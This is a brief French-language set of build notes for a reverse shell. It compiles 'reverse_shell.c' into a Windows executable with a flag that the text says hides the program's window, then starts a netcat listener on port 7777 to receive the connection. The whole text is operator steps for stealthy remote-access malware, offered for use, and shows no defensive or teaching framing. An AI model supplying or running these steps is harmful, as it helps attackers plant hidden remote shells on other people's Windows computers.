pour compiler:
```x86_64-w64-mingw32-gcc reverse_shell.c -o main.exe -lws2_32 -mwindows```
(le -mwindows cache la fenetre du .exe)

démarrer le listener:
```nc -lvnp 7777```